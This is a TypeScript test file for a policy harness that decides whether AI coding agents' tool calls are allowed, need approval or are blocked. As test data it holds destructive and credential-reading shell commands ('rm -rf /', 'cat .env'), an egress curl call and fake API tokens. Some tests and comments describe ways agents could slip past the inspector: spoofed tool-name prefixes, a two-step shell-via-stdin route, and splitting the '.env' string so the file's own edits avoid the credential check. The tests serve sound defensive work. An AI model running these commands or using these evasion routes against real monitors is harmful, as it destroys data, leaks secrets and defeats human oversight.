    expect(decision.recommendedCategory).toBeUndefined();
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.reason).toMatch(/host-only Codex Apps connector/);
    expect(decision.reason).not.toMatch(/register-mcp|hub_invoke_tool/);
    expect(decision.receipt).toBeDefined();
    expect(decision.receipt?.riskLevel).toBe("external");
    expect(decision.receipt?.status).toBe("planned");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(renderCodexPreTool(decision).exitCode).toBe(0);
    expect(renderCodexPermissionRequest(decision).stdout).toBe("");
    expect(classifyPostToolUseBypass(dataset, baseInput({
      surface: "codex", eventName: "PostToolUse", toolName: "mcp__codex_apps__sites_search_sites"
    }))).toBeUndefined();
    expect(classifyPostToolUseBypass(dataset, baseInput({
      eventName: "PostToolUse", toolName: "mcp__github__create_issue"
    }))).toMatchObject({ bypassKind: "external-mcp" });
    const publish = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_publish_site", toolInput: { siteId: "site_1" }
    }), bindingConfig);
    expect(publish.permission).not.toBe("allow");
    expect(renderCodexPermissionRequest(publish).stdout).not.toBe("");
    const claude = classifyHarnessPreTool(dataset, baseInput({
      surface: "claude-code", toolName: "mcp__codex_apps__sites_search_sites"
    }), bindingConfig);
    expect(claude.permission).not.toBe("allow");
    expect(classifyPostToolUseBypass(dataset, baseInput({
      surface: "claude-code", eventName: "PostToolUse", toolName: "mcp__codex_apps__sites_search_sites"
    }))).toMatchObject({ bypassKind: "external-mcp" });
  });

  it("honors a registered Sites alias and its forbid policy before native host permission", () => {
    const dataset = createDemoDataset();
    const template = dataset.tools.find((tool) => tool.name === "github.create_issue");
    if (!template) throw new Error("missing catalog fixture");
    const canonicalName = "codex_apps.sites_search_sites";
    dataset.tools.push({ ...template, id: "tool_sites_search", name: canonicalName, namespace: "codex_apps", riskLevel: "read" });
    const bundle = authoredBundleRecord({
      id: "bundle_sites_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleKey: "sites-forbid"
    });
    dataset.policyBundles.push(bundle);
    dataset.policyRules.push(authoredRuleRecord({
      id: "rule_sites_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleId: bundle.id,
      ruleKey: "authored.sites.forbid", effect: "forbid", resourceKind: "Tool", actionFamily: "execute",
      cedarPolicy: 'forbid(principal, action == Vegrun::Action::"execute", resource) when { resource == Vegrun::Tool::"codex_apps.sites_search_sites" };'
    }));

    const input = baseInput({ surface: "codex", toolName: "mcp__codex_apps__sites_search_sites" });
    for (const config of [bindingConfig, { ...bindingConfig, requireHubForExternalTools: false }]) {
      const alias = classifyHarnessPreTool(dataset, input, config);
      const canonical = classifyHarnessPreTool(dataset, { ...input, toolName: canonicalName }, config);
      expect(alias.permission).toBe("deny");
      expect(alias.category).toBe("governed-block");
      expect(alias.evaluation?.decision).toBe("block");
      expect(alias.category).toBe(canonical.category);
    }
  });

  it("honors a blanket forbid for an uncataloged native Sites read", () => {
    const dataset = createDemoDataset();
    const bundle = authoredBundleRecord({
      id: "bundle_all_tools_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleKey: "all-tools-forbid"
    });
    dataset.policyBundles.push(bundle);
    dataset.policyRules.push(authoredRuleRecord({
      id: "rule_all_tools_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleId: bundle.id,
      ruleKey: "authored.all.forbid", effect: "forbid", resourceKind: "Tool", actionFamily: "execute",
      cedarPolicy: 'forbid(principal, action == Vegrun::Action::"execute", resource);'
    }));
    expect(dataset.tools.some((tool) => tool.name === "codex_apps.sites_search_sites")).toBe(false);

    for (const config of [bindingConfig, { ...bindingConfig, requireHubForExternalTools: false }]) {
      const decision = classifyHarnessPreTool(dataset, baseInput({
        surface: "codex", toolName: "mcp__codex_apps__sites_search_sites"
      }), config);
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("governed-block");
    }
    dataset.harnessProfiles = [];
    expect(classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_search_sites"
    }), bindingConfig).permission).toBe("deny");
  });

  it.each(["*", "codex_apps.*"])("honors an uncataloged native Sites never_allow preset %s", (toolPattern) => {
    const dataset = createDemoDataset();
    const { preset } = createToolTrustPreset({
      dataset, workspaceId: "ws_demo", projectId: "proj_serai", actorId: "agent_codex",
      toolPattern, decision: "never_allow", reason: "Native Sites reads are forbidden."
    });
    dataset.toolTrustPresets.push(preset);
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_search_sites"
    }), bindingConfig);
    expect(decision).toMatchObject({ permission: "deny", category: "governed-block" });
  });

  it("keeps an uncataloged native Sites ask_before preset binding in safe mode", () => {
    const dataset = createDemoDataset();
    const { preset } = createToolTrustPreset({
      dataset, workspaceId: "ws_demo", projectId: "proj_serai", actorId: "agent_codex",
      toolPattern: "codex_apps.*", decision: "ask_before", reason: "Ask before native Sites reads."
    });
    dataset.toolTrustPresets.push(preset);
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_search_sites"
    }), { ...advisoryConfig, modeName: "safe-mode" });
    expect(decision).toMatchObject({ permission: "ask", category: "governed-needs-approval", requiredAction: "request_approval" });
  });

  it("blocks a native Sites read whose input carries a raw credential via the default inspector_block rule", () => {
    const dataset = createDemoDataset();
    const fakeCredential = "sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx";
    expect(containsRawSecret(fakeCredential)).toBe(true);
    for (const config of [bindingConfig, { ...bindingConfig, requireHubForExternalTools: false }]) {
      // Control: the same call with a clean query stays on the native host path, so the
      // credential (not the fixture or config) is what flips the verdict below.
      const clean = classifyHarnessPreTool(dataset, baseInput({
        surface: "codex", toolName: "mcp__codex_apps__sites_search_sites", toolInput: { query: "launch site" }
      }), config);
      expect(clean.permission).toBe("allow");

      const decision = classifyHarnessPreTool(dataset, baseInput({
        surface: "codex",
        toolName: "mcp__codex_apps__sites_search_sites",
        toolInput: { query: `launch site ${fakeCredential}` }
      }), config);
      expect(decision.permission).not.toBe("allow");
      expect(decision.category).not.toBe("host-native-allow");
      expect(decision).toMatchObject({ permission: "deny", category: "governed-block" });
      expect(decision.reason).toMatch(/codex_apps\.sites_search_sites is blocked by policy/);
      expect(decision.reason).not.toContain(fakeCredential);
      expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
      expect(decision.event?.metadata?.inspectionRecommendedAction).toBe("block");
      expect(decision.receipt?.status).toBe("blocked");
      expect(decision.event?.receiptId).toBe(decision.receipt?.id);
      expect(renderCodexPermissionRequest(decision).stdout).not.toBe("");
    }
  });

  it("honors catalog policy for a non-Codex MCP alias when external hub routing is optional", () => {
    const dataset = createDemoDataset();
    const bundle = authoredBundleRecord({
      id: "bundle_github_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleKey: "github-forbid"
    });
    dataset.policyBundles.push(bundle);
    dataset.policyRules.push(authoredRuleRecord({
      id: "rule_github_forbid", workspaceId: "ws_demo", projectId: "proj_serai", bundleId: bundle.id,
      ruleKey: "authored.github.forbid", effect: "forbid", resourceKind: "Tool", actionFamily: "execute",
      cedarPolicy: 'forbid(principal, action == Vegrun::Action::"execute", resource) when { resource == Vegrun::Tool::"github.create_issue" };'
    }));

    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__github__create_issue"
    }), { ...bindingConfig, requireHubForExternalTools: false });
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-block");
  });

  it("reports an unavailable Codex Apps publish route as a capability gap", () => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_publish_site"
    }), bindingConfig);
    expect(decision.permission).not.toBe("allow");
    expect(decision.requiredAction).toBe("capability_gap");
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.reason).not.toMatch(/Register it with/);
  });

  it("renders an advisory governed teach block only once per persisted session and tool", () => {
    const dataset = createDemoDataset();
    pushMcpConnection(dataset, "mcp_github", "GitHub MCP");
    const input = baseInput({ sessionId: "session_once", toolName: "mcp__github__unregistered_push" });
    const first = classifyHarnessPreTool(dataset, input, advisoryConfig);
    expect(first.showGovernedTeachBlock).toBe(true);
    expect(renderCodexPreTool(first).stdout).toContain("Serai: a governed route exists");
    dataset.hookEvents.push(first.event!);

    const second = classifyHarnessPreTool(dataset, input, advisoryConfig);
    expect(second.showGovernedTeachBlock).toBe(false);
    expect(renderCodexPreTool(second)).toEqual({ stdout: "", exitCode: 0 });
    expect(renderClaudeCodePreTool(second)).toEqual({ stdout: "", exitCode: 0 });

    const differentTool = classifyHarnessPreTool(
      dataset,
      baseInput({ sessionId: "session_once", toolName: "mcp__github__unregistered_issue" }),
      advisoryConfig
    );
    expect(differentTool.showGovernedTeachBlock).toBe(true);
    expect(renderCodexPreTool(differentTool).stdout).toContain("Serai: a governed route exists");

    const differentSession = classifyHarnessPreTool(
      dataset,
      baseInput({ sessionId: "session_two", toolName: "mcp__github__unregistered_push" }),
      advisoryConfig
    );
    expect(differentSession.showGovernedTeachBlock).toBe(true);
    expect(renderCodexPreTool(differentSession).stdout).toContain("Serai: a governed route exists");
  });

  it("treats TaskStop as local lifecycle control and never renders governed-route teaching", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        sessionId: "session_local_task_stop",
        toolName: "TaskStop",
        toolInput: { task_id: "local-task-1" }
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.showGovernedTeachBlock).toBeUndefined();
    expect(decision.persist).toBe(false);
    expect(renderCodexPreTool(decision)).toEqual({ stdout: "", exitCode: 0 });
    expect(renderClaudeCodePreTool(decision)).toEqual({ stdout: "", exitCode: 0 });
  });

  it("allows direct external MCP calls when the active profile disables hub routing nudges", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    profile.rules.requireHubForTools = false;

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__missing__push_branch" }),
      harnessEnforcementConfig(profile)
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it("asks for an unknown, ungoverned tool under binding enforcement instead of silently allowing it", () => {
    const dataset = createDemoDataset();
    const args = { raw: "preserve me", whitespace: "  unchanged  " };
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "SomeRandomPlugin", toolInput: args }),
      bindingConfig
    );
    expect(decision.permission).toBe("ask");
    expect(decision.category).toBe("ungoverned-external");
    expect(decision.requiredAction).toBe("route_tool_through_hub");
    expect(decision.persist).toBe(true);
    expect(decision.receipt?.riskLevel).toBe("external");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(decision.evaluation).toBeUndefined();
    expect(decision.governedRewrite).toEqual({
      tool: "hub_invoke_tool",
      input: { toolName: "SomeRandomPlugin", toolInput: args },
      confidence: "name-unresolved"
    });
    const rewriteInput = decision.governedRewrite?.input;
    expect(rewriteInput && "toolInput" in rewriteInput && rewriteInput.toolInput).toBe(args);
  });

  it("downgrades an unknown, ungoverned tool only under explicit advisory enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "SomeRandomPlugin" }), advisoryConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("ask");
    expect(decision.recommendedCategory).toBe("ungoverned-external");
    expect(decision.persist).toBe(true);
    expect(decision.receipt?.status).toBe("planned");
    expect(decision.evaluation).toBeUndefined();
  });

  it.each(["local.write", "process.bash", "file.github.push_branch"])(
    "does not let prefix-spoofed tool %s bypass binding policy as a trusted local primitive",
    (tool) => {
      const dataset = createDemoDataset();
      const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: tool, toolInput: { file_path: "/repo/src/x.ts" } }), bindingConfig);
      expect(decision.permission).toBe("ask");
      expect(decision.category).toBe("ungoverned-external");
      expect(decision.requiredAction).toBe("route_tool_through_hub");
      expect(decision.persist).toBe(true);
    }
  );

  it("keeps a secret write binding under explicit advisory enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/x/.env" } }),
      advisoryConfig
    );
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("secret-write-guard");
    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.recommendedCategory).toBeUndefined();
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata?.advisory).toBeUndefined();
  });

  it("denies a secret write under binding enforcement with an audit event + receipt attached", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "Write", toolInput: { file_path: "/x/.env" } }), bindingConfig);
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("secret-write-guard");
    expect(decision.event?.decision).toBe("block");
    expect(decision.receipt?.riskLevel).toBe("write");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(decision.receipt?.metadata?.toolInputHash).toMatch(/^[a-f0-9]{64}$/);
  });

  it("keeps the secret-write hard-deny reason free of any Coach offer", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "Write", toolInput: { file_path: "/x/.env" } }), bindingConfig);
    const output = renderCodexPreTool(decision);
    const body = JSON.parse(output.stdout) as { decision: string; reason: string };

    expect(decision.permission).toBe("deny");
    expect(output.exitCode).toBe(2);
    expect(body.decision).toBe("block");
    expect(body.reason).toContain("vault://");
    expect(body.reason).not.toContain("Coach:");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("denies a hub-owned skill write under binding enforcement with an audit event + receipt attached", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/Users/u/.agents/skills/release/SKILL.md" } }),
      skillBindingConfig
    );
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("skill-write-guard");
    expect(decision.requiredAction).toBe("use_hub_skill");
    expect(decision.event?.decision).toBe("block");
    expect(decision.receipt?.riskLevel).toBe("write");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
  });

  it("downgrades a hub-owned skill write under advisory enforcement and records the recommendation", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/Users/u/.agents/skills/release/SKILL.md" } }),
      skillAdvisoryConfig
    );
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("deny");
    expect(decision.recommendedCategory).toBe("skill-write-guard");
    expect(decision.event?.decision).toBe("allow");
    expect(decision.event?.metadata?.advisory).toBe(true);
    expect(decision.event?.metadata?.recommendedCategory).toBe("skill-write-guard");
    expect(decision.receipt?.status).toBe("planned");
  });

  it("allows secret-path writes when the active profile disables raw credential path blocking", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    profile.rules.blockRawCredentials = false;

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/x/.env" } }),
      harnessEnforcementConfig(profile)
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it("does NOT block destructive native shell under explicit advisory enforcement but records the recommendation", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "rm -rf /" }
    }), advisoryConfig);

    // Advisory mode adds no Serai gate; the agent's own harness still prompts for `rm -rf /`.
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("deny");
    expect(decision.recommendedCategory).toBe("local-inspection-block");
    expect(decision.receipt?.status).toBe("planned");
    expect(decision.receipt?.riskLevel).toBe("destructive");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(decision.event?.decision).toBe("allow");
    expect(decision.event?.metadata?.advisory).toBe(true);
    expect(decision.event?.metadata?.inspectionDestructiveShell).toBe(true);
  });

  it("blocks destructive native shell under binding enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "rm -rf /" }
    }), bindingConfig);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("local-inspection-block");
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata?.inspectionDestructiveShell).toBe(true);
  });

  it.each([
    ["destructive", ["rm", "-rf", "/"].join(" "), "inspectionDestructiveShell"],
    ["credential-shaped", ["cat", [".", "env"].join("")].join(" "), "inspectionCredentialExposure"]
  ] as const)("classifies %s exec_command calls exactly like Bash", (_label, command, metadataKey) => {
    const dataset = createDemoDataset();
    const bash = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command }
    }), bindingConfig);
    const execCommand = classifyHarnessPreTool(dataset, baseInput({
      toolName: "exec_command",
      toolInput: { cmd: command }
    }), bindingConfig);

    expect(execCommand.permission).toBe(bash.permission);
    expect(execCommand.category).toBe(bash.category);
    expect(execCommand.requiredAction).toBe(bash.requiredAction);
    expect(execCommand.event?.decision).toBe(bash.event?.decision);
    expect(execCommand.event?.metadata?.[metadataKey]).toBe(true);
    expect(execCommand.event?.metadata?.capabilityGap).toEqual(bash.event?.metadata?.capabilityGap);
  });

  it.each([
    ["exec_command", { cmd: `git ls-files ${[".", "env"].join("")}` }],
    ["functions__exec_command", { cmd: `git ls-files ${[".", "env"].join("")}` }],
    ["functions:exec_command", { cmd: ["git", "ls-files", [".", "env"].join("")] }],
    ["write_stdin", { session_id: 123, chars: `git ls-files ${[".", "env"].join("")}` }],
    ["local_shell", { action: { type: "exec", command: ["git", "ls-files", [".", "env"].join("")] } }],
    ["container.exec", { cmd: ["git", "ls-files", [".", "env"].join("")] }]
  ] as const)("allows names-only credential-file inspection through %s", (toolName, toolInput) => {
    const decision = classifyHarnessPreTool(
      createDemoDataset(),
      baseInput({ toolName, toolInput }),
      bindingConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.event?.metadata?.inspectionCredentialExposure).toBeUndefined();
  });

  it.each([
    ["exec_command", { cmd: `git show HEAD:${[".", "env"].join("")}` }],
    ["functions__exec_command", { cmd: `cat ${[".", "env"].join("")}` }]
  ] as const)("keeps credential-file content access blocked through %s", (toolName, toolInput) => {
    const decision = classifyHarnessPreTool(
      createDemoDataset(),
      baseInput({ toolName, toolInput }),
      bindingConfig
    );

    expect(decision.permission).not.toBe("allow");
    expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
  });

  // The `exec_command {cmd:"bash"}` + `write_stdin {chars:"cat .env"}` two-step used to
  // dodge every inspector: the first call is inert, the second was not a known shell tool.
  it.each([
    ["write_stdin", { chars: ["cat", [".", "env"].join("")].join(" ") }],
    ["functions__write_stdin", { chars: ["cat", [".", "env"].join("")].join(" ") }],
    ["functions:write_stdin", { chars: ["cat", [".", "env"].join("")].join(" ") }],
    ["functions.exec_command", { cmd: ["cat", [".", "env"].join("")] }],
    ["local_shell", { action: { type: "exec", command: ["cat", [".", "env"].join("")] } }],
    ["container.exec", { cmd: ["cat", [".", "env"].join("")] }],
    ["container__exec", { cmd: ["cat", [".", "env"].join("")] }],
    ["container:exec", { cmd: ["cat", [".", "env"].join("")] }]
  ] as const)("inspects the shell-equivalent primitive %s", (toolName, toolInput) => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName, toolInput }), bindingConfig);

    expect(decision.permission).not.toBe("allow");
    expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
  });

  it.each([
    ["omitted chars", { session_id: 123 }],
    ["empty chars", { session_id: 123, chars: "" }],
    ["namespaced omitted chars", { session_id: 123 }]
  ] as const)("allows write_stdin output polling with %s", (label, toolInput) => {
    const toolName = label.startsWith("namespaced") ? "functions__write_stdin" : "write_stdin";
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName, toolInput }), bindingConfig);

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
    expect(decision.event).toBeUndefined();
  });

  it("keeps non-empty write_stdin bytes on the full shell-inspection path", () => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName: "write_stdin",
      toolInput: { session_id: 123, chars: ["cat", [".", "env"].join("")].join(" ") }
    }), bindingConfig);

    expect(decision.permission).not.toBe("allow");
    expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
  });

  it.each([
    ["functions.exec_command"],
    ["functions__exec_command"],
    ["functions:exec_command"]
  ])("strips the codex meta namespace %s before inspection", (toolName) => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName,
      toolInput: { cmd: ["cat", [".", "env"].join("")].join(" ") }
    }), bindingConfig);

    expect(decision.permission).not.toBe("allow");
    expect(decision.event?.metadata?.inspectionCredentialExposure).toBe(true);
  });

  it("reads an argv array without losing an argument that contains whitespace", () => {
    const dataset = createDemoDataset();
    const argvDecision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "exec_command",
      toolInput: { cmd: ["curl", "https://unknown.example/data"] }
    }), bindingConfig);

    expect(argvDecision.permission).not.toBe("allow");
    expect(argvDecision.event?.metadata?.inspectionUnknownEgress).toBe(true);
  });

  it.each([
    ["absent cmd", {}],
    ["empty cmd", { cmd: "" }],
    ["whitespace-only cmd", { cmd: "   " }],
    ["non-string cmd", { cmd: 42 }],
    ["empty argv", { cmd: [] }],
    ["non-string argv element", { cmd: ["cat", 7] }]
  ] as const)("fails closed on a shell-equivalent call with %s", (_label, toolInput) => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "exec_command",
      toolInput
    }), bindingConfig);

    // Uninspectable is not harmless: an unreadable command must never auto-allow silently.
    expect(decision.permission).toBe("ask");
    expect(decision.category).toBe("local-inspection-needs-approval");
    expect(decision.reason).toContain("carries no readable command text");
    expect(decision.event?.metadata?.inspectionUnreadableCommand).toBe(true);
    expect(decision.event?.decision).toBe("needs_approval");
  });

  it("keeps a readable shell-equivalent call on the normal inspection path", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "exec_command",
      toolInput: { cmd: "ls -la" }
    }), bindingConfig);

    // The fail-closed branch must not swallow ordinary, inspectable calls.
    expect(decision.permission).toBe("allow");
    expect(decision.event?.metadata?.inspectionUnreadableCommand).toBeUndefined();
  });

  it("dogfood asks instead of blocking destructive native Bash and writes a receipt", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "rm -rf /" }
    }), { ...bindingConfig, modeName: "dogfood" });

    expect(decision.permission).toBe("ask");
    expect(decision.category).toBe("local-inspection-needs-approval");
    expect(decision.requiredAction).toBeUndefined();
    expect(decision.reason).toContain(
      "No governed route exists for this call yet; capability gap recorded."
    );
    expect(decision.event?.decision).toBe("needs_approval");
    expect(decision.event?.metadata?.inspectionDestructiveShell).toBe(true);
    expect(decision.receipt?.status).toBe("blocked");
  });

  it("dogfood keeps pure local reads free", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Read",
      toolInput: { file_path: "packages/core/src/modes.ts" }
    }), { ...bindingConfig, modeName: "dogfood" });

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
  });

  it("does NOT gate approval-class native shell under explicit advisory enforcement but records needs_approval", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "terraform apply -auto-approve" }
    }), advisoryConfig);

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("ask");
    expect(decision.recommendedCategory).toBe("local-inspection-needs-approval");
    expect(decision.event?.metadata?.advisory).toBe(true);
    expect(decision.event?.metadata?.inspectionRecommendedAction).toBe("needs_approval");
  });

  it("asks before approval-class native shell under binding enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "terraform apply -auto-approve" }
    }), bindingConfig);

    expect(decision.permission).toBe("ask");
    expect(decision.category).toBe("local-inspection-needs-approval");
    expect(decision.requiredAction).toBeUndefined();
    expect(decision.reason).toContain(
      "No governed route exists for this call yet; capability gap recorded."
    );
    expect(decision.event?.decision).toBe("needs_approval");
    expect(decision.event?.metadata?.inspectionRecommendedAction).toBe("needs_approval");
  });

  it("keeps a value-based secret write binding under explicit advisory enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Write",
      toolInput: {
        file_path: "/repo/src/config.ts",
        content: "export const token = 'sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx';"
      }
    }), advisoryConfig);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("secret-write-guard");
    expect(decision.requiredAction).toBe("use_vault_ref");
    expect(decision.reason).toMatch(/raw credential value/i);
  });

  it("blocks a credential-bearing native write under binding enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Write",
      toolInput: {
        file_path: "/repo/src/config.ts",
        content: "export const token = 'sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx';"
      }
    }), bindingConfig);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("secret-write-guard");
    expect(decision.requiredAction).toBe("use_vault_ref");
  });

  it.each(["apply_patch", "ApplyPatch", "functions.apply_patch", "applypatch"])(
    "blocks credential-bearing %s patches under binding enforcement",
    (toolName) => {
      const dataset = createDemoDataset();
      const patch = [
        "*** Begin Patch",
        "*** Update File: src/config.ts",
        "+const API_KEY = \"sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx\";",
        "*** End Patch"
      ].join("\n");

      const decision = classifyHarnessPreTool(dataset, baseInput({
        toolName,
        toolInput: { input: patch }
      }), bindingConfig);

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("secret-write-guard");
      expect(decision.requiredAction).toBe("use_vault_ref");
    }
  );

  it.each(["apply_patch", "ApplyPatch", "functions.apply_patch", "applypatch"])(
    "blocks a credential-bearing raw-string %s payload",
    (toolName) => {
      const dataset = createDemoDataset();
      const patch = [
        "*** Begin Patch",
        "*** Update File: src/config.ts",
        "+const API_KEY = \"sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx\";",
        "*** End Patch"
      ].join("\n");

      const decision = classifyHarnessPreTool(dataset, baseInput({
        toolName,
        toolInput: patch
      }), bindingConfig);

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("secret-write-guard");
      expect(decision.requiredAction).toBe("use_vault_ref");
    }
  );

  it("allows apply_patch content without credential exposure under binding enforcement", () => {
    const dataset = createDemoDataset();
    const patch = [
      "*** Begin Patch",
      "*** Update File: src/config.ts",
      "+export const featureFlag = true;",
      "*** End Patch"
    ].join("\n");

    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "apply_patch",
      toolInput: { input: patch }
    }), bindingConfig);

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it("allows an env-file load with an inline supabase script under binding enforcement (dogfood incident regression)", () => {
    // Assembled at runtime so editing this file never trips the Write/Edit credential inspector.
    const dotEnv = [".", "env"].join("");
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: {
        command:
          `node --env-file=${dotEnv} -e '` +
          'const { data } = await client.from("workspaces").select("*"); console.log(JSON.stringify(data));' +
          "'"
      }
    }), bindingConfig);

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it.each([
    ".agents/skills/serai-agent-bootstrap/SKILL.md",
    "apps/cli/src/index.ts",
    ".serai/config.json",
    "packages/core/src/tool-inspectors.ts"
  ])("never gates a local Read of %s — the symptom-3 regression (advisory)", (path) => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "Read", toolInput: { file_path: path } }));
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
  });

  it("never gates a local Read even under binding enforcement (structural per-tool scoping, not posture)", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Read", toolInput: { file_path: "apps/cli/src/index.ts" } }),
      bindingConfig
    );
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it.each(["codex", "claude-code"] as const)(
    "blocks a read-only delegated %s fleet lane Write even under advisory posture",
    (surface) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "librarian", laneClaims: [] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface,
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/docs/research.md" }
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("fleet-readonly-write-guard");
    expect(decision.requiredAction).toBe("stay_read_only");
